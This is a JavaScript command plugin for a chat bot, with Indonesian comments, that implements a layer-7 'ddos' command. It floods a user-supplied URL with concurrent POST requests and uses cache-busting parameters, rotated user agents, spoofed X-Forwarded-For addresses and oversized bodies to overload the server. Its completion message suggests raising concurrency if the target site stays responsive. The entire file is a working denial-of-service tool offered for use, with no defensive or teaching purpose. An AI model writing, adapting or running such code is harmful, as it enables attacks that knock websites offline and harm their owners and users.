import { createLegacyCommandPlugin } from '../../library/commandPluginRuntime.js';

export const legacySource = `
// ===== DEPS =====
var axiosValue = (await import('axios')).default;

var userAgents = [
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
  'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.1 Safari/605.1.15',
  'Mozilla/5.0 (Linux; Android 13; SM-S908B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/112.0.0.0 Mobile Safari/537.36',
  'Mozilla/5.0 (iPhone; CPU iPhone OS 16_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.5 Mobile/15E148 Safari/604.1'
];

// Generate string acak panjang buat nge-bypass cache & bikin server kelelahan parsing request
var generateCacheBuster = function() {
  return Math.random().toString(36).substring(2, 15) + Math.random().toString(36).substring(2, 15);
};

var fireRequest = async function(baseUrl) {
  try {
    // 1. Cache Bypass: Tambahin parameter acak biar CDN gak bisa ngasih dari cache
    var url = baseUrl;
    if (!url.includes('?')) url += '?';
    url += '&_cb=' + generateCacheBuster() + '=' + generateCacheBuster();

    var headers = {
      'User-Agent': userAgents[Math.floor(Math.random() * userAgents.length)],
      'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8',
      'Accept-Language': 'en-US,en;q=0.5',
      'Accept-Encoding': 'gzip, deflate, br', // Maksa server kompres (CPU kerja)
      'Connection': 'keep-alive',
      'Cache-Control': 'no-cache, no-store, must-revalidate',
      'Pragma': 'no-cache',
      'Expires': '0',
      'X-Forwarded-For': Math.floor(Math.random() * 255) + '.' + Math.floor(Math.random() * 255) + '.' + Math.floor(Math.random() * 255) + '.' + Math.floor(Math.random() * 255),
      'Referer': baseUrl
    };

    // 2. POST Flood: Lebih berat dari GET karena server nge-parse body
    await axiosValue.post(url, {
      data: generateCacheBuster().repeat(100), // Kirim payload JSON gemuk
      timestamp: Date.now()
    }, {
      headers: headers,
      timeout: 8000, // Timeout lebih lama biar koneksi nyangkut
      validateStatus: function() { return true; } 
    });
    return true;
  } catch (e) {
    return false;
  }
};

// ===== ROUTER =====
switch (String(command || '').toLowerCase()) {

case 'ddos':
case 'l7': {
  if (!isCreator) {
    await Reply(mess.owner);
    return true;
  }

  var args = String(q || '').trim().split(' ');
  var targetUrl = args[0];
  var duration = parseInt(args[1]) || 30; 
  var concurrency = parseInt(args[2]) || 100; // Default naik jadi 100

  if (!targetUrl || !targetUrl.startsWith('http')) {
    await Reply('❌ Format salah.\\n\\n*Penggunaan:*\\n' + prefix + 'ddos <url> <durasi_detik> <concurrency>\\n\\n*Contoh:*\\n' + prefix + 'ddos https://target.com 120 200');
    return true;
  }

  if (duration > 300) {
    await Reply('❌ Maksimal durasi 300 detik biar VPS gak kena suspend provider.');
    return true;
  }

  await Reply('🔥 *ADVANCED L7 FLOOD STARTED* 🔥\\n\\n🎯 Target: ' + targetUrl + '\\n⏱️ Durasi: ' + duration + ' detik\\n⚡ Concurrency: ' + concurrency + ' req/loop\\n🛡️ Mode: Cache-Bypass + POST Flood\\n\\n_Proses berjalan di background..._');

  // Jalanin di background
  (async function() {
    var startTime = Date.now();
    var endTime = startTime + (duration * 1000);
    var totalRequests = 0;
    var successCount = 0;

    while (Date.now() < endTime) {
      var promises = [];
      for (var i = 0; i < concurrency; i++) {
        promises.push(fireRequest(targetUrl));
      }
      
      var results = await Promise.all(promises);
      
      for (var j = 0; j < results.length; j++) {
        if (results[j]) successCount++;
        totalRequests++;
      }

      // Jeda 50ms (lebih brutal dari sebelumnya)
      await new Promise(function(r) { setTimeout(r, 50); });
    }

    var totalTime = ((Date.now() - startTime) / 1000).toFixed(2);
    var rps = (totalRequests / totalTime).toFixed(0);

    var report = '✅ *FLOOD FINISHED* ✅\\n\\n';
    report += '🎯 Target: ' + targetUrl + '\\n';
    report += '⏱️ Waktu: ' + totalTime + ' detik\\n';
    report += '📦 Total Request: ' + totalRequests + '\\n';
    report += '📈 Rata-rata: ' + rps + ' req/s\\n\\n';
    report += '_Coba buka webnya pake browser mode Incognito. Kalau masih cepet, naikin concurrency jadi 500._';

    await conn.sendMessage(m.chat, { text: report }, { quoted: m });
  })();

  return true;
}

default:
  return false;
}
`;

export default createLegacyCommandPlugin({
  name: 'command:ddosl7',
  commands: ['ddos'],
  delegates: [],
  source: legacySource,
  fallbackIfUnmatched: true
});